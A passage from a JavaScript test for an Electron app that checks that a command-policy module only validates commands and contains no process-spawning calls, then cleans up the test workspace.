      const tc = fs.readFileSync(path.join(__dirname, '..', 'electron/lib/dual-brain/test-commands.js'), 'utf8').replace(/\/\*[\s\S]*?\*\//g, '');
      t.ok('the command policy only validates: it spawns nothing', !/child_process|\bspawn\(|\bexec\(|execFile/.test(tc));
    }
  } finally {
    workspace.setRoot(prevRoot);
    for (const m of open) { try { m.internal.close(); } catch (_) { /* */ } }
    rm(base);
  }
};
